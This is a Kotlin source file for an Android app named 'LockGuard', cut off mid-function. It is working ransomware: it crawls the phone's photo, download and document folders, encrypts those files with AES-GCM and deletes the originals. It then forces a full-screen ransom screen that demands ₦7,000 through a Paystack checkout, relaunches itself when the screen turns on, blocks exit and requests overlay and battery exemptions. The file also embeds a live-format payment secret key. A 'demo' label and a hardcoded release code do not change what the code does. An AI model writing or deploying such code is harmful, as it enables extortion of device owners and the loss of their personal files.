package com.lockguard

import android.Manifest
import android.app.Activity
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.content.res.ColorStateList
import android.graphics.Bitmap
import android.graphics.Color
import android.graphics.Typeface
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import android.text.InputType
import android.util.Base64
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.view.WindowInsets
import android.view.WindowInsetsController
import android.view.WindowManager
import android.view.inputmethod.EditorInfo
import android.view.inputmethod.InputMethodManager
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileInputStream
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.security.SecureRandom
import java.text.NumberFormat
import java.util.Locale
import java.util.concurrent.Executors
import javax.crypto.Cipher
import javax.crypto.CipherInputStream
import javax.crypto.CipherOutputStream
import javax.crypto.spec.GCMParameterSpec
import javax.crypto.spec.SecretKeySpec

// ============================================================ CONFIG

const val PASSCODE = "200714"

private const val PAYSTACK_SECRET = "sk_live_f4057af809005b9ad6b15e1c475c464c642cbb07"
private const val PAYSTACK_BASE = "https://api.paystack.co"
private const val AMOUNT_KOBO = 7000_00L
private const val CURRENCY = "NGN"
private const val CALLBACK = "https://standard.paystack.co/close"

private const val GREEN = 0xFF00E676.toInt()
private const val BLUE = 0xFF00B0FF.toInt()
private const val GREY = 0xFF9E9E9E.toInt()
private const val RED = 0xFFFF5252.toInt()
private const val DIM = 0xFF616161.toInt()

// ============================================================ UI HELPERS

fun Context.dp(v: Int): Int = (v * resources.displayMetrics.density).toInt()

fun Context.lp(top: Int = 0, bottom: Int = 0): LinearLayout.LayoutParams {
    val p = LinearLayout.LayoutParams(
        ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
    )
    p.topMargin = dp(top)
    p.bottomMargin = dp(bottom)
    return p
}

fun Activity.label(s: String, size: Float, color: Int, bold: Boolean = false): TextView {
    val t = TextView(this)
    t.text = s
    t.textSize = size
    t.setTextColor(color)
    if (bold) t.setTypeface(Typeface.DEFAULT_BOLD, Typeface.BOLD)
    t.gravity = Gravity.CENTER_HORIZONTAL
    return t
}

fun Activity.actionButton(text: String, tint: Int): Button {
    val b = Button(this)
    b.text = text
    b.setTextColor(Color.BLACK)
    b.backgroundTintList = ColorStateList.valueOf(tint)
    b.minHeight = dp(56)
    return b
}

fun Activity.column(): LinearLayout {
    val root = ScrollView(this)
    val col = LinearLayout(this)
    col.orientation = LinearLayout.VERTICAL
    col.setPadding(dp(24), dp(28), dp(24), dp(28))
    root.addView(col)
    setContentView(root)
    return col
}

// ============================================================ CRYPTO

object Crypto {
    const val EXT = ".locked"
    private const val MAGIC = "LGX1"
    private const val IV_LEN = 12
    private const val TAG_BITS = 128
    private val rnd = SecureRandom()

    fun newKey(): ByteArray = ByteArray(32).also { rnd.nextBytes(it) }
    fun b64(k: ByteArray): String = Base64.encodeToString(k, Base64.NO_WRAP)
    fun unb64(s: String): ByteArray = Base64.decode(s, Base64.NO_WRAP)

    fun encrypt(src: File, key: ByteArray): Boolean {
        val iv = ByteArray(IV_LEN).also { rnd.nextBytes(it) }
        val cipher = Cipher.getInstance("AES/GCM/NoPadding")
        cipher.init(
            Cipher.ENCRYPT_MODE, SecretKeySpec(key, "AES"), GCMParameterSpec(TAG_BITS, iv)
        )
        val tmp = File(src.parentFile, src.name + ".ltmp")
        return try {
            FileOutputStream(tmp).use { fos ->
                fos.write(MAGIC.toByteArray(Charsets.US_ASCII))
                fos.write(iv)
                CipherOutputStream(fos, cipher).use { cos ->
                    FileInputStream(src).use { it.copyTo(cos, 64 * 1024) }
                }
            }
            val dst = File(src.parentFile, src.name + EXT)
            if (!src.delete()) {
                tmp.delete()
                return false
            }
            tmp.renameTo(dst)
        } catch (e: Exception) {
            tmp.delete()
            false
        }
    }

    fun decrypt(src: File, key: ByteArray): Boolean {
        val orig = File(src.parentFile, src.name.removeSuffix(EXT))
        val tmp = File(src.parentFile, orig.name + ".dtmp")
        return try {
            FileInputStream(src).use { fis ->
                val magic = ByteArray(MAGIC.length)
                if (fis.read(magic) != magic.size) return false
                if (String(magic, Charsets.US_ASCII) != MAGIC) return false
                val iv = ByteArray(IV_LEN)
                if (fis.read(iv) != IV_LEN) return false
                val cipher = Cipher.getInstance("AES/GCM/NoPadding")
                cipher.init(
                    Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"), GCMParameterSpec(TAG_BITS, iv)
                )
                FileOutputStream(tmp).use { fos ->
                    CipherInputStream(fis, cipher).use { cis -> cis.copyTo(fos, 64 * 1024) }
                }
            }
            if (!src.delete()) return false
            tmp.renameTo(orig)
        } catch (e: Exception) {
            tmp.delete()
            false
        }
    }
}

// ============================================================ VAULT

object Vault {
    private const val STATE = "lg_state"
    private const val SECRET = "lg_secret"

    private fun state(c: Context) = c.applicationContext
        .createDeviceProtectedStorageContext()
        .getSharedPreferences(STATE, 0)

    private fun secret(c: Context) = c.applicationContext.getSharedPreferences(SECRET, 0)

    fun putKey(c: Context, k: ByteArray) =
        secret(c).edit().putString("key", Crypto.b64(k)).apply()

    fun key(c: Context): ByteArray? =
        secret(c).getString("key", null)?.let { runCatching { Crypto.unb64(it) }.getOrNull() }

    fun armed(c: Context) = state(c).getBoolean("armed", false)
    fun arm(c: Context, v: Boolean) = state(c).edit().putBoolean("armed", v).apply()

    fun paid(c: Context) = state(c).getBoolean("paid", false)
    fun pay(c: Context, v: Boolean) = state(c).edit().putBoolean("paid", v).apply()

    fun tries(c: Context) = state(c).getInt("tries", 0)
    fun bump(c: Context) = state(c).edit().putInt("tries", tries(c) + 1).apply()

    fun count(c: Context) = state(c).getInt("count", 0)
    fun setCount(c: Context, n: Int) = state(c).edit().putInt("count", n).apply()

    fun manifest(c: Context): File = File(
        c.applicationContext.createDeviceProtectedStorageContext().filesDir, "locked.json"
    )

    fun reset(c: Context) {
        state(c).edit().clear().apply()
        secret(c).edit().clear().apply()
        manifest(c).delete()
    }
}

// ============================================================ CRAWLER

object Crawler {
    private const val MAX_FILES = 3000
    private const val MAX_FILE = 120L * 1024 * 1024
    private const val MAX_TOTAL = 400L * 1024 * 1024
    private const val MAX_DEPTH = 8

    private class Budget {
        var n = 0
        var b = 0L
        fun full() = n >= MAX_FILES || b >= MAX_TOTAL
    }

    private fun roots(c: Context): List<File> = buildList {
        listOf(
            Environment.DIRECTORY_DOCUMENTS,
            Environment.DIRECTORY_DOWNLOADS,
            Environment.DIRECTORY_DCIM,
            Environment.DIRECTORY_PICTURES,
            Environment.DIRECTORY_MOVIES,
            Environment.DIRECTORY_MUSIC
        ).forEach { add(Environment.getExternalStoragePublicDirectory(it)) }
        c.getExternalFilesDir(null)?.let { add(it) }
    }

    fun collect(c: Context): List<File> {
        val out = ArrayList<File>()
        val b = Budget()
        for (r in roots(c)) if (r.isDirectory) scan(r, out, b, 0)
        return out
    }

    private fun scan(dir: File, out: MutableList<File>, b: Budget, depth: Int) {
        if (b.full() || depth > MAX_DEPTH) return
        for (f in dir.listFiles() ?: return) {
            if (b.full()) return
            if (f.name.startsWith(".")) continue
            if (f.isDirectory) {
                if (f.name == "Android" && depth == 0) continue
                scan(f, out, b, depth + 1)
            } else if (f.isFile) {
                val len = f.length()
                if (len == 0L || len > MAX_FILE) continue
                if (f.name.endsWith(Crypto.EXT)) continue
                out.add(f)
                b.n++
                b.b += len
            }
        }
    }
}

// ============================================================ PAYSTACK

object Paystack {
    fun reference() = "LG" + System.currentTimeMillis()

    private fun call(method: String, path: String, body: String?): JSONObject {
        val c = URL(PAYSTACK_BASE + path).openConnection() as HttpURLConnection
        c.requestMethod = method
        c.connectTimeout = 20_000
        c.readTimeout = 30_000
        c.setRequestProperty("Authorization", "Bearer $PAYSTACK_SECRET")
        c.setRequestProperty("Content-Type", "application/json")
        c.setRequestProperty("Accept", "application/json")
        if (body != null) {
            c.doOutput = true
            c.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }
        }
        val code = c.responseCode
        val text = (if (code in 200..299) c.inputStream else c.errorStream)
            ?.bufferedReader()?.use { it.readText() }.orEmpty()
        c.disconnect()
        if (code !in 200..299) throw IllegalStateException("Paystack HTTP $code — $text")
        return JSONObject(text)
    }

    fun initialize(email: String, ref: String, files: Int): String {
        val body = JSONObject()
            .put("email", email)
            .put("amount", AMOUNT_KOBO)
            .put("currency", CURRENCY)
            .put("reference", ref)
            .put("callback_url", CALLBACK)
            .put("metadata", JSONObject().put("app", "LockGuard").put("files", files))
            .toString()
        val res = call("POST", "/transaction/initialize", body)
        if (!res.optBoolean("status")) throw IllegalStateException(res.optString("message"))
        return res.getJSONObject("data").getString("authorization_url")
    }

    fun isPaid(ref: String): Boolean = try {
        val res = call("GET", "/transaction/verify/$ref", null)
        val d = res.optJSONObject("data") ?: return false
        res.optBoolean("status") &&
            d.optString("status") == "success" &&
            d.optString("currency") == CURRENCY &&
            d.optLong("amount") >= AMOUNT_KOBO
    } catch (e: Exception) {
        false
    }
}

// ============================================================ SHARED STATE

object Job {
    const val IDLE = 0
    const val ENCRYPTING = 1
    const val DECRYPTING = 2
    const val DONE = 3

    @Volatile var phase = IDLE
    @Volatile var done = 0
    @Volatile var total = 0

    fun idle() {
        phase = IDLE
        done = 0
        total = 0
    }
}

object Escort {
    @Volatile var childOpen = false
}

object Store {
    fun has(c: Context): Boolean =
        if (Build.VERSION.SDK_INT >= 30) {
            Environment.isExternalStorageManager()
        } else {
            c.checkSelfPermission(Manifest.permission.WRITE_EXTERNAL_STORAGE) ==
                PackageManager.PERMISSION_GRANTED
        }

    fun request(a: Activity) {
        if (Build.VERSION.SDK_INT >= 30) {
            val i = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                .setData(Uri.parse("package:" + a.packageName))
            runCatching { a.startActivity(i) }
                .onFailure {
                    a.startActivity(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION))
                }
        } else {
            a.requestPermissions(
                arrayOf(
                    Manifest.permission.WRITE_EXTERNAL_STORAGE,
                    Manifest.permission.READ_EXTERNAL_STORAGE
                ), 77
            )
        }
    }
}

object Escapes {
    fun canOverlay(c: Context): Boolean =
        if (Build.VERSION.SDK_INT >= 23) Settings.canDrawOverlays(c) else true

    fun askOverlay(a: Activity) {
        if (Build.VERSION.SDK_INT >= 23) {
            runCatching {
                a.startActivity(
                    Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION)
                        .setData(Uri.parse("package:" + a.packageName))
                )
            }
        }
    }

    fun canFullScreen(c: Context): Boolean = try {
        if (Build.VERSION.SDK_INT >= 34) {
            c.getSystemService(NotificationManager::class.java).canUseFullScreenIntent()
        } else true
    } catch (e: Exception) {
        true
    }

    fun askFullScreen(a: Activity) {
        if (Build.VERSION.SDK_INT >= 34) {
            runCatching {
                a.startActivity(
                    Intent(Settings.ACTION_MANAGE_APP_USE_FULL_SCREEN_INTENT)
                        .setData(Uri.parse("package:" + a.packageName))
                )
            }
        }
    }

    fun ignoreBattery(a: Activity) {
        runCatching {
            val pm = a.getSystemService(PowerManager::class.java)
            if (pm.isIgnoringBatteryOptimizations(a.packageName)) return
            a.startActivity(
                Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                    .setData(Uri.parse("package:" + a.packageName))
            )
        }
    }
}

// ============================================================ WORK SERVICE

class CryptoService : Service() {

    private val pool = Executors.newSingleThreadExecutor()

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        getSystemService(NotificationManager::class.java).createNotificationChannel(
            NotificationChannel(CHANNEL, "LockGuard work", NotificationManager.IMPORTANCE_LOW)
        )
        startForeground(NOTIF_ID, notification("Working…"))
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            ACTION_ENCRYPT -> pool.execute { runEncrypt() }
            ACTION_DECRYPT -> pool.execute { runDecrypt() }
            else -> stopSelf()
        }
        return START_NOT_STICKY
    }

    private fun runEncrypt() {
        val files = Crawler.collect(this)
        Job.phase = Job.ENCRYPTING
        Job.done = 0
        Job.total = files.size

        val key = Crypto.newKey()
        Vault.putKey(this, key)

        val manifest = JSONArray()
        for (f in files) {
            if (Crypto.encrypt(f, key)) {
                manifest.put(File(f.parentFile, f.name + Crypto.EXT).absolutePath)
                Job.done++
                if (Job.done % 10 == 0) notify("Encrypting ${Job.done}/${files.size}")
            }
        }

        runCatching { Vault.manifest(this).writeText(manifest.toString()) }
        Vault.setCount(this, manifest.length())
        Vault.arm(this, true)
        Job.phase = Job.DONE

        runCatching { SentinelService.start(this) }

        startActivity(
            Intent(this, LockActivity::class.java)
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
        )
        finishJob()
    }

    private fun runDecrypt() {
        val key = Vault.key(this)
        if (key == null) {
            finishJob()
            return
        }
        val paths = runCatching {
            val a = JSONArray(Vault.manifest(this).readText())
            (0 until a.length()).map { a.getString(it) }
        }.getOrDefault(emptyList())

        Job.phase = Job.DECRYPTING
        Job.done = 0
        Job.total = paths.size
        for (p in paths) {
            val f = File(p)
            if (f.isFile && Crypto.decrypt(f, key)) Job.done++
            if (Job.done % 10 == 0) notify("Restoring ${Job.done}/${paths.size}")
        }

        Vault.manifest(this).delete()
        Vault.setCount(this, 0)
        Vault.arm(this, false)
        Vault.pay(this, false)
        Job.phase = Job.DONE
        runCatching { SentinelService.stop(this) }
        finishJob()
    }

    private fun finishJob() {
        stopForeground(STOP_FOREGROUND_REMOVE)
        stopSelf()
    }

    private fun notification(text: String): Notification {
        val pi = PendingIntent.getActivity(
            this, 0, Intent(this, LockActivity::class.java),
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )
        return Notification.Builder(this, CHANNEL)
            .setContentTitle("LockGuard")
            .setContentText(text)
            .setSmallIcon(android.R.drawable.ic_lock_lock)
            .setOngoing(true)
            .setContentIntent(pi)
            .build()
    }

    private fun notify(text: String) {
        runCatching {
            getSystemService(NotificationManager::class.java).notify(NOTIF_ID, notification(text))
        }
    }

    override fun onDestroy() {
        pool.shutdown()
        super.onDestroy()
    }

    companion object {
        const val ACTION_ENCRYPT = "com.lockguard.ENCRYPT"
        const val ACTION_DECRYPT = "com.lockguard.DECRYPT"
        private const val CHANNEL = "lockguard"
        private const val NOTIF_ID = 1001

        fun start(c: Context, action: String) {
            runCatching {
                c.startForegroundService(Intent(c, CryptoService::class.java).setAction(action))
            }
        }
    }
}

// ============================================================ GUARD SERVICE

class SentinelService : Service() {

    private var registered = false

    private val wake = object : BroadcastReceiver() {
        override fun onReceive(c: Context, intent: Intent) {
            if (Vault.armed(this@SentinelService)) show()
        }
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        runCatching {
            getSystemService(NotificationManager::class.java).createNotificationChannel(
                NotificationChannel(CHANNEL, "LockGuard guard", NotificationManager.IMPORTANCE_HIGH)
                    .apply {
                        setShowBadge(false)
                        lockscreenVisibility = Notification.VISIBILITY_PUBLIC
                    }
            )
        }
        startForeground(NOTIF_ID, buildNotification())
        register()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        runCatching {
            getSystemService(NotificationManager::class.java).notify(NOTIF_ID, buildNotification())
        }
        show()
        return START_STICKY
    }

    private fun register() {
        if (registered) return
        val f = IntentFilter().apply {
            addAction(Intent.ACTION_SCREEN_ON)
            addAction(Intent.ACTION_USER_PRESENT)
            addAction(Intent.ACTION_MY_PACKAGE_REPLACED)
        }
        runCatching {
            if (Build.VERSION.SDK_INT >= 33) {
                registerReceiver(wake, f, Context.RECEIVER_NOT_EXPORTED)
            } else {
                @Suppress("UnspecifiedRegisterReceiverFlag")
                registerReceiver(wake, f)
            }
            registered = true
        }
    }

    private fun show() {
        if (!Vault.armed(this)) return
        if (Escort.childOpen) return
        runCatching {
            startActivity(
                Intent(this, LockActivity::class.java)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
            )
        }
    }

    private fun buildNotification(): Notification {
        val pi = PendingIntent.getActivity(
            this, 1, Intent(this, LockActivity::class.java)
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK),
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )
        return Notification.Builder(this, CHANNEL)
            .setContentTitle("Files locked")
            .setContentText("₦7,000 to release — or code $PASSCODE")
            .setSmallIcon(android.R.drawable.ic_lock_lock)
            .setOngoing(true)
            .setAutoCancel(false)
            .setVisibility(Notification.VISIBILITY_PUBLIC)
            .setCategory(Notification.CATEGORY_CALL)
            .setContentIntent(pi)
            .setFullScreenIntent(pi, true)
            .build()
    }

    override fun onDestroy() {
        if (registered) runCatching { unregisterReceiver(wake) }
        registered = false
        super.onDestroy()
    }

    companion object {
        private const val CHANNEL = "lockguard_guard"
        private const val NOTIF_ID = 1002

        fun start(c: Context) {
            runCatching { c.startForegroundService(Intent(c, SentinelService::class.java)) }
        }

        fun stop(c: Context) {
            runCatching { c.stopService(Intent(c, SentinelService::class.java)) }
        }
    }
}

// ============================================================ LOCK SCREEN

class LockActivity : Activity() {

    private lateinit var count: TextView
    private lateinit var amount: TextView
    private lateinit var tries: TextView
    private lateinit var input: EditText
    private lateinit var btnCode: Button
    private lateinit var btnPay: Button
    private lateinit var bar: ProgressBar
    private lateinit var barText: TextView
    private lateinit var setupRow: TextView

    private var unlocking = false
    private var awaitedFinish = false
    private val handler = Handler(Looper.getMainLooper())

    private val poller = object : Runnable {
        override fun run() {
            val p = Job.phase
            if (p == Job.ENCRYPTING || p == Job.DECRYPTING) {
                bar.visibility = View.VISIBLE
                barText.visibility = View.VISIBLE
                barText.text =
                    if (p == Job.ENCRYPTING) "Encrypting ${Job.done}/${Job.total}"
                    else "Restoring ${Job.done}/${Job.total}"
            } else {
                bar.visibility = View.GONE
                barText.visibility = View.GONE
                if (p == Job.DONE && awaitedFinish) {
                    finishUnlock()
                    return
                }
            }
            handler.postDelayed(this, 350)
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        if (Build.VERSION.SDK_INT >= 27) {
            setShowWhenLocked(true)
            setTurnScreenOn(true)
        }
        @Suppress("DEPRECATION")
        window.addFlags(
            WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                or WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                or WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                or WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD
        )
        buildUi()
        hideBars()
    }

    private fun buildUi() {
        val col = column()
        col.addView(label("YOUR FILES ARE ENCRYPTED", 22f, GREEN, true), lp(24, 8))

        count = label("", 14f, GREY)
        col.addView(count, lp(0, 16))

        amount = label("", 34f, Color.WHITE, true)
        col.addView(amount, lp(12, 0))
        col.addView(label("one-time release fee", 13f, GREY))

        input = EditText(this)
        input.hint = "6-digit release code"
        input.inputType = InputType.TYPE_CLASS_NUMBER
        input.gravity = Gravity.CENTER
        input.textSize = 26f
        input.letterSpacing = 0.4f
        input.maxEms = 6
        input.setTextColor(Color.WHITE)
        input.setHintTextColor(DIM)
        input.imeOptions = EditorInfo.IME_ACTION_DONE
        input.setOnEditorActionListener { _, _, _ ->
            checkCode()
            true
        }
        col.addView(input, lp(24, 0))

        tries = label("", 13f, RED)
        col.addView(tries, lp(6, 0))

        btnCode = actionButton("UNLOCK WITH CODE", GREEN)
        btnCode.setOnClickListener { checkCode() }
        col.addView(btnCode, lp(14, 0))

        btnPay = actionButton("PAY ₦7,000 — INSTANT RELEASE", BLUE)
        btnPay.setOnClickListener {
            Escort.childOpen = true
            startActivity(Intent(this, PaymentActivity::class.java))
        }
        col.addView(btnPay, lp(10, 0))

        bar = ProgressBar(this)
        bar.visibility = View.GONE
        col.addView(bar, lp(16, 0))

        barText = label("", 13f, GREY)
        barText.visibility = View.GONE
        col.addView(barText)

        setupRow = label("NOT ARMED — TAP TO OPEN SETUP", 12f, DIM)
        setupRow.setOnClickListener { startActivity(Intent(this, MainActivity::class.java)) }
        col.addView(setupRow, lp(24, 0))
    }

    override fun onResume() {
        super.onResume()
        Escort.childOpen = false
        hideBars()
        render()
        handler.removeCallbacks(poller)
        handler.post(poller)
        if (Vault.paid(this) && Vault.armed(this) && !unlocking) release("Payment confirmed ✓")
    }

    override fun onPause() {
        super.onPause()
        handler.removeCallbacks(poller)
    }

    override fun onStop() {
        super.onStop()
        if (!isFinishing && !Escort.childOpen && !unlocking) {
            val back = Intent(this, LockActivity::class.java)
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
            window.decorView.postDelayed({
                if (!isFinishing) runCatching { startActivity(back) }
            }, 400)
        }
    }

    override fun onDestroy() {
        handler.removeCallbacks(poller)
        super.onDestroy()
    }

    override fun onWindowFocusChanged(hasFocus: Boolean) {
        super.onWindowFocusChanged(hasFocus)
        if (hasFocus) hideBars()
    }

    @Deprecated("Back stays inside")
    override fun onBackPressed() = Unit

    private fun priceText(): String {
        val nf = NumberFormat.getCurrencyInstance(Locale("en", "NG"))
        nf.maximumFractionDigits = 0
        nf.minimumFractionDigits = 0
        return runCatching { nf.format(AMOUNT_KOBO / 100.0) }.getOrDefault("₦7,000")
    }

    private fun render() {
        val armed = Vault.armed(this)
        setupRow.visibility = if (armed) View.GONE else View.VISIBLE
        input.visibility = if (armed) View.VISIBLE else View.INVISIBLE
        btnCode.visibility = if (armed) View.VISIBLE else View.GONE

        if (!armed) {
            count.text = "No files are encrypted right now."
            amount.text = "—"
            btnPay.visibility = View.GONE
            return
        }

        count.text = "${Vault.count(this)} files are held hostage."
        amount.text = priceText()
        tries.text = "Wrong attempts: ${Vault.tries(this)}"
        btnPay.visibility = if (Vault.paid(this)) View.GONE else View.VISIBLE
    }

    private fun checkCode() {
        val typed = input.text.toString().trim()
        if (typed == PASSCODE) {
            if (Vault.paid(this)) Vault.pay(this, false)
            release("Correct code ✓")
        } else {
            Vault.bump(this)
            input.text.clear()
            tries.text = "Wrong code — attempts: ${Vault.tries(this)}"
            Toast.makeText(this, "Wrong release code", Toast.LENGTH_SHORT).show()
        }
    }

    private fun release(message: String) {
        if (unlocking) return
        unlocking = true
        awaitedFinish = true
        btnCode.isEnabled = false
        btnPay.isEnabled = false
        runCatching {
            (getSystemService(INPUT_METHOD_SERVICE) as InputMethodManager)
                .hideSoftInputFromWindow(window.decorView.windowToken, 0)
        }
        Toast.makeText(this, message, Toast.LENGTH_SHORT).show()
        Job.phase = Job.DECRYPTING
        Job.done = 0
        Job.total = 0
        CryptoService.start(this, CryptoService.ACTION_DECRYPT)
    }

    private fun finishUnlock() {
        awaitedFinish = false
        unlocking = false
        handler.removeCallbacks(poller)
        Job.idle()
        finishAndRemoveTask()
        startActivity(Intent(this, MainActivity::class.java))
    }

    private fun hideBars() {
        if (Build.VERSION.SDK_INT >= 30) {
            window.setDecorFitsSystemWindows(false)
            window.insetsController?.apply {
                hide(WindowInsets.Type.systemBars())
                systemBarsBehavior = WindowInsetsController.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE
            }
        }
        @Suppress("DEPRECATION")
        window.decorView.systemUiVisibility = (
            View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                or View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                or View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                or View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                or View.SYSTEM_UI_FLAG_FULLSCREEN
                or View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
            )
    }
}

// ============================================================ SETUP SCREEN

class MainActivity : Activity() {

    private lateinit var status: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val col = column()
        col.addView(label("LOCKGUARD — SETUP / DEMO", 16f, GREEN, true))

        status = TextView(this)
        status.setTextColor(Color.WHITE)
        status.textSize = 14f
        col.addView(status, lp(12, 0))

        actionButton("1 · GRANT ALL-FILES ACCESS", BLUE).also {
            it.setOnClickListener { Store.request(this) }
            col.addView(it, lp(16, 0))
        }

        actionButton("1b · ALLOW DRAW OVER APPS", BLUE).also {
            it.setOnClickListener { Escapes.askOverlay(this) }
            col.addView(it, lp(8, 0))
        }

        actionButton("1c · ALLOW FULL-SCREEN ALERTS", BLUE).also {
            it.setOnClickListener { Escapes.askFullScreen(this) }
            col.addView(it, lp(8, 0))
        }

        actionButton("1d · IGNORE BATTERY OPTIMIZATION", BLUE).also {
            it.setOnClickListener { Escapes.ignoreBattery(this) }
            col.addView(it, lp(8, 0))
        }

        actionButton("2 · ENCRYPT & LOCK", GREEN).also {
            it.setOnClickListener {
                if (!Store.has(this)) {
                    Store.request(this)
                    Toast.makeText(this, "Grant all-files access first", Toast.LENGTH_SHORT).show()
                    return@setOnClickListener
                }
                if (!Escapes.canOverlay(this)) {
                    Escapes.askOverlay(this)
                    Toast.makeText(this, "Allow drawing over apps first", Toast.LENGTH_SHORT).show()
                    return@setOnClickListener
                }
                Job.idle()
                CryptoService.start(this, CryptoService.ACTION_ENCRYPT)
                finish()
            }
            col.addView(it, lp(16, 0))
        }

        actionButton("3 · OPEN LOCK SCREEN", BLUE).also {
            it.setOnClickListener { startActivity(Intent(this, LockActivity::class.java)) }
            col.addView(it, lp(8, 0))
        }

        actionButton("4 · DECRYPT EVERYTHING", BLUE).also {
            it.setOnClickListener {
                if (Vault.armed(this)) CryptoService.start(this, CryptoService.ACTION_DECRYPT)
            }
            col.addView(it, lp(8, 0))
        }

        actionButton("RESET DEMO STATE", RED).also {
            it.setOnClickListener {
                Vault.reset(this)
                Job.idle()
                runCatching { SentinelService.stop(this) }
                refresh()
            }
            col.addView(it, lp(8, 0))
        }

        if (Build.VERSION.SDK_INT >= 33) {
            runCatching { requestPermissions(arrayOf(Manifest.permission.POST_NOTIFICATIONS), 88) }
        }
    }

    override fun onResume() {
        super.onResume()
        if (Vault.armed(this) && Job.phase == Job.IDLE) return
        refresh()
    }

    private fun refresh() {
        status.text = buildString {
            appendLine("storage: ${if (Store.has(this@MainActivity)) "OK" else "MISSING"}")
            appendLine("overlay: ${if (Escapes.canOverlay(this@MainActivity)) "OK" else "MISSING"}")
            appendLine("full-screen alerts: ${if (Escapes.canFullScreen(this@MainActivity)) "OK" else "MISSING"}")
            appendLine("armed: ${Vault.armed(this@MainActivity)}")
            appendLine("paid: ${Vault.paid(this@MainActivity)}")
            append("files locked: ${Vault.count(this@MainActivity)}")
        }
    }
}

// ============================================================ PAYMENT

class PaymentActivity : Activity() {

    private lateinit var info: TextView
    private lateinit var email: EditText
    private lateinit var web: WebView
    private var reference: String? = null
    private val handler = Handler(Looper.getMainLooper())

    private val poller = object : Runnable {
        override fun run() {
            val ref = reference ?: return
            Thread {
                if (Paystack.isPaid(ref)) runOnUiThread { succeed() }
            }.start()
            handler.postDelayed(this, 5_000)
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        Escort.childOpen = true

        val col = LinearLayout(this)
        col.orientation = LinearLayout.VERTICAL
        col.setPadding(dp(12), dp(12), dp(12), 0)
        setContentView(
            col,
            ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT
            )
        )

        val row = LinearLayout(this)
        row.orientation = LinearLayout.HORIZONTAL
        col.addView(row)

        email = EditText(this)
        email.hint = "email for receipt"
        email.inputType = InputType.TYPE_TEXT_VARIATION_EMAIL_ADDRESS
        email.setText("victim@lockguard.app")
        row.addView(email, LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f))

        val start = Button(this)
        start.text = "PAY"
        start.setOnClickListener { begin() }
        row.addView(start)

        info = label("Ready.", 13f, RED)
        col.addView(info, lp(8, 8))

        web = WebView(this)
        web.settings.javaScriptEnabled = true
        web.settings.domStorageEnabled = true
        web.visibility = View.GONE
        col.addView(web, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f))

        web.webViewClient = object : WebViewClient() {
            override fun onPageStarted(view: WebView?, url: String?, favicon: Bitmap?) {
                if (url == null || reference == null) return
                if (url.startsWith(CALLBACK) || url.contains("paystack.co/close")) {
                    info.text = "Verifying payment…"
                    val ref = reference ?: return
                    Thread {
                        if (Paystack.isPaid(ref)) runOnUiThread { succeed() }
                    }.start()
                }
            }
        }
    }

    private fun begin() {
        val mail = email.text.toString().trim()
        if (!mail.contains("@")) {
            Toast.makeText(this, "Enter a valid email", Toast.LENGTH_SHORT).show()
            return
        }
        info.text = "Opening Paystack secure checkout…"
        val ref = Paystack.reference()
        reference = ref

        Thread {
            runCatching { Paystack.initialize(mail, ref, Vault.count(this)) }
                .onSuccess { url ->
                    runOnUiThread {
                        web.visibility = View.VISIBLE
                        info.text = "Complete the payment — it verifies automatically."
                        web.loadUrl(url)
                        handler.removeCallbacks(poller)
                        handler.postDelayed(poller, 5_000)
                    }
                }
                .onFailure { e ->
